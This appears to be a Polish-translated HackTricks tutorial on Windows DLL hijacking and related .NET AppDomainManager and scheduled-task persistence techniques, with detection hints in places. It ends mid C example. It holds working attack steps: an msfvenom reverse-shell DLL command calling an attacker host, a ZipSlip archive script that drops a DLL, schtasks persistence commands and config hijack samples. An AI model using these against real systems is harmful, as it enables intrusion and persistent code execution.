# <span class="translation-source-anchor" id="dll-hijacking"></span>Przechwytywanie bibliotek DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

Przechwytywanie bibliotek DLL polega na skłonieniu zaufanej aplikacji do załadowania złośliwej biblioteki DLL. Termin ten obejmuje kilka taktyk, takich jak **podszywanie się pod bibliotekę DLL, wstrzykiwanie jej i ładowanie jej jako zależności (side-loading)**. Stosuje się go głównie do wykonywania kodu i zapewniania trwałego dostępu, a rzadziej do eskalacji uprawnień. Choć tutaj nacisk położono na eskalację uprawnień, sposób przechwytywania pozostaje taki sam niezależnie od celu.

### <span class="translation-source-anchor" id="common-techniques"></span>Typowe techniki

Stosuje się kilka metod przechwytywania bibliotek DLL, a skuteczność każdej z nich zależy od sposobu, w jaki aplikacja ładuje biblioteki DLL:<sup>[[4]](#references)</sup>

1. **Podmiana biblioteki DLL**: Zastąpienie prawdziwej biblioteki DLL złośliwą, opcjonalnie z użyciem DLL Proxying w celu zachowania funkcjonalności oryginalnej biblioteki.
2. **Przechwycenie kolejności wyszukiwania bibliotek DLL**: Umieszczenie złośliwej biblioteki DLL w ścieżce przeszukiwanej przed lokalizacją prawidłowej biblioteki, z wykorzystaniem sposobu wyszukiwania stosowanego przez aplikację.
3. **Przechwycenie nieistniejącej biblioteki DLL**: Utworzenie złośliwej biblioteki DLL, którą aplikacja załaduje, uznając ją za wymaganą bibliotekę, choć ta w rzeczywistości nie istnieje.
4. **Przekierowanie biblioteki DLL**: Zmodyfikowanie parametrów wyszukiwania, takich jak `%PATH%` lub pliki `.exe.manifest` / `.exe.local`, aby skierować aplikację do złośliwej biblioteki DLL.
5. **Podmiana biblioteki DLL w WinSxS**: Zastąpienie prawidłowej biblioteki DLL złośliwym odpowiednikiem w katalogu WinSxS; metoda ta często wiąże się z ładowaniem biblioteki DLL jako zależności.
6. **Przechwycenie biblioteki DLL przez ścieżkę względną**: Umieszczenie złośliwej biblioteki DLL wraz ze skopiowaną aplikacją w katalogu kontrolowanym przez użytkownika, podobnie jak w technikach Binary Proxy Execution.

Aplikacja może też implementować **własny mechanizm ładowania bibliotek DLL**. Proces uprzywilejowany może przeglądać katalog podrzędny, taki jak `Libraries` lub `Plugins`, i przekazywać wybraną bibliotekę DLL do procesu pomocniczego, niezależnie od standardowej kolejności wyszukiwania bibliotek DLL w Windows. Jeśli inne konto może tworzyć pliki dokładnie w tym katalogu, należy potraktować to jako wskazówkę do dalszej analizy: potwierdzić tożsamość procesu, efektywną listę ACL katalogu, regułę wyboru pliku oraz możliwość doprowadzenia do operacji ładowania. Sam fakt, że katalog obok pliku wykonywalnego jest zapisywalny, nie dowodzi, że proces ładuje z niego biblioteki DLL.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Modyfikowanie importów PE po instalacji

Klasyczne ładowanie biblioteki DLL jako zależności pozostawia zaufany plik PE bez zmian i wykorzystuje sposób rozstrzygania nazw bibliotek DLL. **Modyfikowanie importów (import grafting)** polega natomiast na zmianie pliku PE ładowanego już przez zaufany program. Atakujący dodaje deskryptor importu oraz powiązane wpisy tablic wyszukiwania i IAT dla kontrolowanej przez siebie biblioteki DLL. Gdy Windows rekurencyjnie rozstrzyga tę zależność, mapuje dodaną bibliotekę DLL i uruchamia jej kod inicjalizacyjny wewnątrz skądinąd prawidłowego procesu. Jest to modyfikacja pliku PE na dysku, a nie ta sama operacja co zastąpienie wskaźnika funkcji w działającej tablicy IAT za pomocą hooka działającego w czasie wykonania.<sup>[[31]](#references)[[32]](#references)</sup>

Zmodyfikowany plik PE może być pośrednią biblioteką DLL dostawcy, a nie plikiem wykonywalnym uruchamianym przez użytkownika lub Harmonogram zadań. Schemat, który można zastosować ponownie, wygląda następująco:<sup>[[32]](#references)</sup>

1. Skopiuj prawidłowy plik wykonywalny i jego zależności do katalogu kontrolowanego przez atakującego.
2. Zmodyfikuj struktury importów jednej z zależności tak, aby odwoływały się do złośliwej biblioteki DLL, zachowując oczekiwane eksporty i normalne działanie tej zależności.
3. Skonfiguruj automatyczne uruchamianie lub zadanie zaplanowane tak, aby uruchamiało prawidłowy plik wykonywalny. Mechanizm ładowania mapuje zmodyfikowaną zależność, a następnie nowo zaimportowaną bibliotekę DLL. Informacje o wyliczaniu zadań znajdziesz w [Eskalacja uprawnień za pomocą wpisów automatycznego uruchamiania](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks).
4. Nie wykonuj czasochłonnych operacji w `DllMain`; zaobserwowany mechanizm ładowania utworzył wątek roboczy i kontynuował w nim etapowe odszyfrowywanie.

Różni się to od ataku na łańcuch dostaw po stronie dostawcy, gdy pakiet dostawcy jest czysty, a modyfikacja importów następuje po instalacji. Przeanalizuj każdy moduł w katalogu zawierającym przygotowane pliki, a nie tylko główny plik EXE: porównaj listy importów zależności i ich hashe ze znaną prawidłową instalacją, zweryfikuj podpisy oraz zbadaj pliki binarne dostawcy uruchamiane z nieoczekiwanych lokalizacji umożliwiających zapis, takich jak `C:\ProgramData`. Zadanie zaplanowane wskazujące na skopiowany moduł raportowania awarii lub aktualizator w takim katalogu jest szczególnie przydatnym punktem wyjścia do dalszej analizy.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Przechwytywanie AppDomainManager (`<exe>.config` + zestaw atakującego)

Klasyczne ładowanie biblioteki DLL jako zależności nie jest jedynym sposobem, aby zaufany proces **.NET Framework** załadował kod atakującego. Jeśli docelowy plik wykonywalny jest aplikacją **zarządzaną**, CLR odczytuje również **plik konfiguracyjny aplikacji** nazwany na podstawie pliku wykonywalnego (na przykład `Setup.exe.config`). Plik ten może definiować niestandardowy **AppDomainManager**. Jeśli konfiguracja wskazuje na zestaw kontrolowany przez atakującego, umieszczony obok pliku EXE, CLR ładuje go **przed rozpoczęciem zwykłego wykonywania kodu aplikacji**, a kod zestawu działa wewnątrz zaufanego procesu.<sup>[[24]](#references)</sup>

Zgodnie ze schematem konfiguracji .NET Framework firmy Microsoft, aby niestandardowy menedżer został użyty, muszą być obecne zarówno `<appDomainManagerAssembly>`, jak i `<appDomainManagerType>`.<sup>[[16]](#references)[[17]](#references)</sup>

Minimalna konfiguracja:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Minimalny menedżer:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Uwagi praktyczne:
- Ta technika jest **specyficzna dla .NET Framework**. Opiera się na parsowaniu konfiguracji przez CLR, a nie na kolejności wyszukiwania bibliotek DLL przez Win32.
- Program hosta musi rzeczywiście być **zarządzanym plikiem EXE**. Szybka weryfikacja: `sigcheck -m target.exe`, `corflags target.exe` lub sprawdzenie obecności **CLR Runtime Header** w metadanych PE.
- Nazwa pliku konfiguracyjnego musi dokładnie odpowiadać nazwie pliku wykonywalnego (`<binary>.config`), a sam plik zwykle znajduje się **obok pliku EXE**.
- Jest to przydatne w przypadku **podpisanych plików binarnych Microsoftu lub innych dostawców**, ponieważ zaufany plik EXE pozostaje niezmieniony, a złośliwy zestaw zarządzany wykonuje się w jego procesie.
- Jeśli masz już możliwość zapisu w katalogu instalatora lub aktualizacji, przejęcie AppDomainManager może posłużyć jako **pierwszy etap**, po którym w kolejnych etapach nastąpi klasyczny DLL sideloading lub ładowanie refleksyjne.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Podpisany typ AppDomainManager jako narzędzie wykorzystujące plik konfiguracyjny

Opisane wyżej typowe przejęcie konfiguracji AppDomainManager wskazuje na zestaw dostarczony przez atakującego. Inna ścieżka w .NET Framework wykorzystuje **podpisany zestaw**, umieszczony obok programu hosta lub dostępny do załadowania w inny sposób, którego typ managera odczytuje dane z kontrolowanego przez atakującego pliku pomocniczego. Atakujący nadal musi kontrolować sąsiadujący z zarządzanym programem hosta plik `.exe.config` oraz pliki pomocnicze; podpis wybranego zestawu nie sprawia, że dane wejściowe z jego konfiguracji są bezpieczne. Mechanizm konfiguracji jest standardowym zachowaniem AppDomainManager, natomiast opisane poniżej łączenie z podpisanym typem zaobserwowano w analizie NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

W tym łańcuchu konfiguracja wybiera `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` z `Microsoft.HostIntegration.Connectors`. Podczas inicjalizacji typ ten szuka `fabric.config` w katalogu aplikacji. Wpis `customType` wskazuje `System.Resources.ResXResourceSet` i przekazuje `Resources.resx` jako argument konstruktora, co pozwala dotrzeć do parsera zasobów bez dostarczania biblioteki DLL managera zbudowanej przez atakującego. Wymaga to, aby związany z AppFabric podpisany zestaw i wskazane klasy frameworka mogły zostać załadowane na systemie docelowym; nie jest to uniwersalna właściwość każdego zarządzanego pliku EXE.<sup>[[35]](#references)</sup> Skonfigurowany AppDomainManager wymaga również aplikacji działającej z pełnym poziomem zaufania; w przeciwnym razie CLR zgłasza `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Zawartość `Resources.resx` jest miejscem docelowym deserializacji, a nie tylko plikiem danych; zobacz [Od RESX do BinaryFormatter i XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Na opisanym etapie moduł ładujący XAML wyprowadzał również klucz AES z hasha SHA-256 **pełnej linii poleceń procesu hosta zapisanej małymi literami** i używał pierwszych 16 bajtów zdekodowanego bloku danych jako wektora IV. Ponowne uruchomienie tych plików z inną linią poleceń powoduje więc błąd odszyfrowania, zanim zostanie załadowany kolejny plik XAML.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager jako moduł pobierający i inicjujący zadanie harmonogramu

Praktyczny schemat włamania polega na połączeniu zaufanego pliku EXE aplikacji zarządzanej zarówno ze złośliwym `*.config`, jak i ze złośliwą biblioteką DLL AppDomainManager, która działa wyłącznie jako **niewielki moduł inicjujący**:<sup>[[25]](#references)</sup>

1. Użytkownik uruchamia podpisany instalator lub aktualizator .NET z wiarygodnej lokalizacji, takiej jak `%USERPROFILE%\Downloads`.
2. Znajdujący się obok plik konfiguracyjny powoduje, że CLR ładuje bibliotekę atakującego **zanim** uruchomi się właściwa logika aplikacji.
3. Złośliwy manager przeprowadza **kontrolę ścieżki** (na przykład kontynuuje tylko wtedy, gdy plik EXE hosta jest uruchamiany z `Downloads`, i pozwala uruchomić drugi etap tylko z `%LOCALAPPDATA%`).
4. Jeśli kontrola zakończy się pomyślnie, pobiera właściwy payload do ścieżki, w której użytkownik ma uprawnienia do zapisu, takiej jak `%LOCALAPPDATA%\PerfWatson2.exe`, i zapewnia trwałość działania za pomocą zaplanowanego zadania.

Dlaczego ten wariant ma znaczenie:
- Podpisany plik EXE hosta pozostaje niezmieniony, więc analiza ograniczona do sprawdzenia hashy głównego pliku binarnego może nie wykryć kompromitacji.
- Prosta **ochrona przed analizą oparta na ścieżkach** jest powszechna: przeniesienie zestawu ZIP/EXE/DLL na Pulpit, do katalogu Temp lub do ścieżki środowiska sandbox może celowo przerwać łańcuch.
- Biblioteka DLL AppDomainManager pierwszego etapu może pozostać niewielka i generować mało sygnałów, podczas gdy właściwy implant jest pobierany później.

Minimalny przykład mechanizmu trwałości często spotykanego w tym schemacie:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Uwagi:
- ` /rl highest` oznacza **najwyższy dostępny** poziom uprawnień dla danego użytkownika lub sesji; samo w sobie nie gwarantuje eskalacji do SYSTEM.
- Tę technikę często trafniej klasyfikuje się jako **wykonywanie kodu lub utrzymywanie dostępu przez nadużycie konfiguracji .NET** niż jako klasyczny DLL hijacking wykorzystujący kolejność wyszukiwania brakujących bibliotek, choć operatorzy często łączą obie techniki.

Punkty zaczepienia przy wykrywaniu:
- Podpisane pliki wykonywalne .NET uruchamiane ze **ścieżek wyodrębniania archiwów ZIP**, `Downloads`, `%TEMP%` lub innych folderów, w których użytkownik ma uprawnienia do zapisu, z **umieszczonym obok** plikiem `<exe>.config`.
- Nowe zadania zaplanowane, których akcja wskazuje na `%LOCALAPPDATA%`, `%APPDATA%` lub `Downloads`, a nazwy naśladują narzędzia aktualizujące przeglądarek lub dostawców oprogramowania.
- Krótkotrwałe procesy inicjujące kod zarządzany, które natychmiast pobierają kolejny plik EXE, a następnie uruchamiają `schtasks.exe`.
- Próbki, które kończą działanie przedwcześnie, jeśli ścieżka pliku wykonywalnego nie odpowiada oczekiwanemu katalogowi w profilu użytkownika.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Przejęcie istniejącego zadania zaplanowanego w celu ponownego uruchomienia łańcucha sideloadingu

Szukając mechanizmów utrzymywania dostępu, nie ograniczaj się do **tworzenia nowego zadania**. Niektóre grupy prowadzące włamania czekają, aż legalny instalator utworzy **zwykłe zadanie aktualizacyjne**, a następnie **zmieniają akcję zadania**, dzięki czemu jego dotychczasowa nazwa, autor i wyzwalacz pozostają znajome osobom broniącym systemu.

Przebieg działań, który można zastosować ponownie:
1. Zainstaluj lub uruchom legalne oprogramowanie i zidentyfikuj zadanie, które zwykle tworzy.
2. Wyeksportuj plik XML zadania i zanotuj bieżące wartości `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Zmień tylko akcję, tak aby zadanie uruchamiało **zaufany plik EXE pełniący rolę hosta** z katalogu przejściowego, w którym użytkownik ma uprawnienia do zapisu. Plik ten następnie ładuje właściwy payload przez sideloading lub AppDomain.
4. Zarejestruj zadanie ponownie pod tą samą nazwą, zamiast tworzyć nowy, rzucający się w oczy artefakt służący utrzymywaniu dostępu.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Dlaczego jest to trudniejsze do wykrycia:
- Nazwa zadania może nadal wyglądać wiarygodnie (na przykład jak nazwa narzędzia aktualizacyjnego producenta).
- Uruchamia je **usługa Harmonogram zadań**, więc weryfikacja procesu nadrzędnego i jego przodków często wykazuje oczekiwany łańcuch uruchomienia zadania zamiast `explorer.exe`.
- Zespoły DFIR, które szukają wyłącznie **nowych nazw zadań**, mogą przeoczyć zadanie zarejestrowane już wcześniej, którego akcja wskazuje teraz na `%LOCALAPPDATA%`, `%APPDATA%` lub inną ścieżkę kontrolowaną przez atakującego.

Szybkie punkty wyjścia do poszukiwań:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Porównaj XML `C:\Windows\System32\Tasks\*` i metadane `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` ze stanem bazowym.
- Generuj alert, gdy **zadanie aktualizacyjne wyglądające na zadanie producenta** uruchamia plik z **katalogów, w których użytkownik ma uprawnienia do zapisu**, lub uruchamia plik EXE .NET, obok którego znajduje się plik `*.config`.

> [!TIP]
> Aby prześledzić krok po kroku łańcuch, w którym do DLL sideloadingu dołożono etap przygotowawczy w HTML, konfiguracje AES-CTR i implanty .NET, zapoznaj się z poniższym przebiegiem.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Powiązanie etapu ładowanego przez DLL sideloading z wierszem poleceń usługi

DLL ładowana przez DLL sideloading może wymagać czegoś więcej niż oczekiwanej nazwy pliku EXE hosta i nazwy DLL. Mandiant opisał loader, który wiąże odszyfrowanie payloadu z argumentem wiersza poleceń i nazwą pliku wykonywalnego hosta.<sup>[[33]](#references)</sup> W późniejszym łańcuchu uruchamianym przez usługę skopiowany, prawidłowy plik hosta ładował znajdujący się obok plik `mscoree.dll`, który eksportował `LockClrVersion` i odszyfrowywał osadzony etap dopiero po wyprowadzeniu klucza AES-128 z argumentu usługi i nazwy bazowej pliku wykonywalnego hosta. Każda wartość wejściowa była obcinana lub dopełniana bajtami NUL do 16 bajtów; kluczem wyznaczanym bajt po bajcie był `argument XOR embedded_key XOR executable_basename`, a następnie payload odszyfrowywano za pomocą AES-CBC bez dopełniania. Zmiana nazwy hosta lub uruchomienie go bez oczekiwanego argumentu zmienia klucz i uniemożliwia odszyfrowanie tego etapu, nawet jeśli DLL nadal się ładuje. Podczas odtwarzania lub analizowania tego wariantu zachowaj dokładnie argument wiersza poleceń i nazwę bazową pliku.<sup>[[34]](#references)</sup>

Jest to **warunek uruchomienia payloadu nałożony na zwykły DLL sideloading**, a nie nowa reguła kolejności wyszukiwania DLL ani samodzielna metoda eskalacji uprawnień. Kontekst bezpieczeństwa usługi określa uzyskany poziom uprawnień. [Przebieg komunikacji C2 wykorzystującej zgłoszenia i pliki GitHub](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) dokumentuje późniejszy mechanizm przesyłania danych osobno.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Znajdowanie brakujących DLL

Najczęstszym sposobem znajdowania brakujących DLL w systemie jest uruchomienie [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) z pakietu sysinternals i **ustawienie** **następujących 2 filtrów**:

![Typowe techniki — znajdowanie brakujących DLL: Najczęstszym sposobem znajdowania brakujących DLL w systemie jest uruchomienie procmon z pakietu sysinternals i ustawienie następujących 2 filtrów](<../../../images/image (961).png>)

![Typowe techniki — znajdowanie brakujących DLL: Najczęstszym sposobem znajdowania brakujących DLL w systemie jest uruchomienie procmon z pakietu sysinternals i ustawienie następujących 2 filtrów](<../../../images/image (230).png>)

a następnie wyświetlenie tylko **aktywności systemu plików**:

![Typowe techniki — znajdowanie brakujących DLL: następnie wyświetl tylko aktywność systemu plików](<../../../images/image (153).png>)

Jeśli szukasz **brakujących DLL w ogóle**, **pozostaw** to uruchomione przez **kilka sekund**.\
Jeśli szukasz **brakującej DLL w konkretnym pliku wykonywalnym**, ustaw kolejny filtr, na przykład **"Process Name" "contains" `<exec name>`**, uruchom ten plik i zatrzymaj przechwytywanie zdarzeń.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Wykorzystywanie brakujących DLL

Aby eskalować uprawnienia, poszukaj **DLL, którą uprzywilejowany proces próbuje załadować** z lokalizacji, w której możesz zapisywać pliki. Może się to zdarzyć, gdy kontrolujesz katalog przeszukiwany przed katalogiem zawierającym prawidłową DLL albo gdy żądana DLL nie istnieje, a Ty możesz zapisywać pliki w jednym z przeszukiwanych katalogów.

### <span class="translation-source-anchor" id="dll-search-order"></span>Kolejność wyszukiwania DLL

**W** [**dokumentacji Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **można znaleźć szczegółowy opis sposobu ładowania DLL.**

**Aplikacje systemu Windows** szukają DLL według zestawu **wstępnie zdefiniowanych ścieżek wyszukiwania** w określonej kolejności. Do DLL hijackingu dochodzi wtedy, gdy szkodliwa DLL zostaje strategicznie umieszczona w jednym z tych katalogów, dzięki czemu ładuje się przed prawidłową DLL. Aby temu zapobiec, należy zadbać o to, by aplikacja odwoływała się do potrzebnych DLL za pomocą ścieżek bezwzględnych.

Poniżej przedstawiono **kolejność wyszukiwania DLL w systemach 32-bitowych**:

1. Katalog, z którego załadowano aplikację.
2. Katalog systemowy. Aby uzyskać ścieżkę do tego katalogu, użyj funkcji [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya).(_C:\Windows\System32_)
3. 16-bitowy katalog systemowy. Nie ma funkcji, która zwraca ścieżkę do tego katalogu, ale jest on przeszukiwany. (_C:\Windows\System_)
4. Katalog Windows. Aby uzyskać ścieżkę do tego katalogu, użyj funkcji [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya).
   1. (_C:\Windows_)
5. Bieżący katalog.
6. Katalogi wymienione w zmiennej środowiskowej PATH. Pamiętaj, że nie obejmuje to ścieżki przypisanej do aplikacji za pomocą klucza rejestru **App Paths**. Klucz **App Paths** nie jest używany przy wyznaczaniu ścieżki wyszukiwania DLL.

Jest to **domyślna** kolejność wyszukiwania przy włączonym **SafeDllSearchMode**. Gdy jest wyłączony, bieżący katalog przesuwa się na drugie miejsce. Aby wyłączyć tę funkcję, utwórz wartość rejestru **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** i ustaw ją na 0 (domyślnie funkcja jest włączona).

Jeśli funkcja [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) zostanie wywołana z flagą **LOAD_WITH_ALTERED_SEARCH_PATH**, wyszukiwanie rozpoczyna się w katalogu modułu wykonywalnego ładowanego przez **LoadLibraryEx**.

DLL można również załadować przy użyciu ścieżki bezwzględnej zamiast nazwy. W takim przypadku Windows szuka samej DLL wyłącznie pod tą ścieżką; zależności żądane według nazwy nadal podlegają odpowiedniej kolejności wyszukiwania.

Istnieją inne sposoby zmiany kolejności wyszukiwania, ale nie będę ich tutaj omawiać.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Połączenie możliwości zapisu dowolnego pliku z przejęciem ładowania brakującej DLL

**Powiązana technika:** [przełączanie punktu montowania z użyciem blokady oplock przeciwko uprzywilejowanemu mechanizmowi naprawczemu](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Użyj filtrów **ProcMon** (`Process Name` = docelowy EXE, `Path` kończy się na `.dll`, `Result` = `NAME NOT FOUND`), aby zebrać nazwy DLL, których proces szuka, ale nie znajduje.<sup>[[14]](#references)</sup>
2. Jeśli plik binarny jest uruchamiany **według harmonogramu lub przez usługę**, umieszczenie DLL o jednej z tych nazw w **katalogu aplikacji** (pozycja #1 w kolejności wyszukiwania) spowoduje jej załadowanie przy następnym uruchomieniu. W jednym przypadku skanera .NET proces szukał `hostfxr.dll` w `C:\samples\app\`, zanim załadował prawidłową kopię z `C:\Program Files\dotnet\fxr\...`.
3. Zbuduj DLL z payloadem (np. reverse shellem) zawierającą dowolny eksport: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Jeśli dysponujesz **możliwością zapisu dowolnego pliku w stylu ZipSlip**, przygotuj archiwum ZIP, którego wpis wychodzi poza katalog rozpakowywania, tak aby DLL trafiła do katalogu aplikacji:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Dostarcz archiwum do monitorowanej skrzynki odbiorczej lub udziału; gdy zaplanowane zadanie ponownie uruchomi proces, załaduje on złośliwą bibliotekę DLL i wykona Twój kod z uprawnieniami konta usługi.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Umieszczenie pliku w katalogu umożliwiającym sideloading biblioteki DLL za pomocą konfiguracji

Zdalnie pobierana **konfiguracja zasobów**, a nie tylko manifest aktualizacji pliku wykonywalnego, może określać, gdzie klient zapisuje pobrane pliki. W podatnych wersjach Sogou Input Method dla systemu Windows sprzed wersji 16.10, `SGTool.exe --appid=scdreg -update` pobrał przez HTTP konfigurację ikon słownika firmowego. Odpowiedź była zaszyfrowana algorytmem AES-256-CBC przy użyciu klucza i wektora IV osadzonych w `SGTool.exe`, więc szyfrowanie nie uwierzytelniało serwera. Atakujący kontrolujący rozwiązywanie nazw DNS lub odpowiedź HTTP mógł dostarczyć zastępczą zaszyfrowaną konfigurację. Zawarte w niej adresy URL pobierania, dopasowywanie `md5` wartości i `icon` Pola określające miejsca docelowe można było zmienić jednocześnie; suma kontrolna potwierdzała integralność plików wybranych przez atakującego, a nie ich pochodzenie od dostawcy.<sup>[[36]](#references)</sup>

Prześledź ciąg: **pole konfiguracji → zapisany plik → wyzwalacz uruchomienia**. W tym przypadku sfałszowane wpisy ikon zapisały podpisany plik wykonywalny jako `\SogouInput\Components\SogouComMgr.exe` i bibliotekę DLL jako `\SogouInput\Components\libcef.dll`. Późniejsza instalacja lub uruchomienie komponentu uruchomiły podmieniony program zarządzający, który załadował znajdującą się obok bibliotekę DLL. Alternatywnie oryginalny program zarządzający mógł uruchomić przygotowany plik wykonywalny narzędzia pomocniczego z katalogu o nazwie zawierającej numer wersji `\Components\biz_center\<version_number>\` katalogu podczas obsługi `-invoke BizCenterComBundle BizCenterCom`; następnie program pomocniczy załadował sąsiednią bibliotekę DLL metodą side-loadingu. Tych metod nie można użyć jednocześnie: pierwsza zastępuje menedżera potrzebnego drugiej. Obie mogą zakłócić działanie aplikacji, a nowa wersja komponentu może ominąć przygotowany katalog wersji. Kod wykonuje się w kontekście komponentu, niekoniecznie z podwyższonymi uprawnieniami. Powiązaną granicę zaufania dotyczącą nieuwierzytelnionych metadanych i sum kontrolnych opisano w sekcji [przejęcie mechanizmu automatycznej aktualizacji](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Wymuszenie sideloadingu przez RTL_USER_PROCESS_PARAMETERS.DllPath

Zaawansowanym sposobem na deterministyczne wpływanie na ścieżkę wyszukiwania bibliotek DLL nowo utworzonego procesu jest ustawienie pola DllPath w RTL_USER_PROCESS_PARAMETERS podczas tworzenia procesu przy użyciu natywnych API ntdll. Podanie w tym polu katalogu kontrolowanego przez atakującego może zmusić proces docelowy, który rozpoznaje importowaną bibliotekę DLL po nazwie (bez ścieżki bezwzględnej i bez użycia flag bezpiecznego ładowania), do załadowania z tego katalogu złośliwej biblioteki DLL.

Główna idea
- Utwórz parametry procesu za pomocą RtlCreateProcessParametersEx i podaj niestandardową wartość DllPath wskazującą kontrolowany przez Ciebie folder (np. katalog, w którym znajduje się Twój dropper/unpacker).
- Utwórz proces za pomocą RtlCreateUserProcess. Gdy docelowy plik binarny rozpoznaje bibliotekę DLL po nazwie, loader uwzględnia podaną wartość DllPath podczas jej wyszukiwania, co umożliwia niezawodny sideloading nawet wtedy, gdy złośliwa biblioteka DLL nie znajduje się w tym samym katalogu co docelowy plik EXE.

Uwagi/ograniczenia
- Dotyczy to tworzonego procesu potomnego; różni się od SetDllDirectory, które wpływa wyłącznie na bieżący proces.
- Proces docelowy musi importować bibliotekę DLL lub ładować ją za pomocą LoadLibrary, podając jej nazwę (bez ścieżki bezwzględnej i bez użycia LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Nie można w ten sposób przejąć ładowania bibliotek z KnownDLLs ani bibliotek wskazanych przez ścieżki bezwzględne zapisane na stałe. Eksporty przekierowane i SxS mogą zmienić kolejność wyszukiwania.

Minimalny przykład w C (ntdll, ciągi szerokoznakowe, uproszczona obsługa błędów):

<details>
<summary>Pełny przykład w C: wymuszenie sideloadingu DLL przez RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
